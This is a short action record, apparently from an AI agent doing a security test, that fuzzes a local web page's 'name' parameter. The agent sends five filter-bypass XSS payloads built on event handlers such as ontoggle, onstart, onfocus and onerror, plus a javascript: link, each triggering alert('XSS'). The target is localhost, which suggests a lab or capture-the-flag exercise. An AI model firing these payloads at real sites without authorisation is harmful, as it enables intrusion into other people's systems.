# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"keyword":"solution-text","max-requests":6,"query":{"name":"{{params(payload)}}"},"timeout":20,"url":"http://127.0.0.1:32925/page","variables":{"payload":["abc","\u003cdetails open ontoggle=alert('XSS')\u003e","\u003cmarquee onstart=alert('XSS')\u003e","\u003ca href=javascript:alert('XSS')\u003eclick\u003c/a\u003e","\u003cselect autofocus onfocus=alert('XSS')\u003e","\u003cvideo\u003e\u003csource onerror=alert('XSS')\u003e"]}},"identifier":"xss_bypass_probe2"}
```

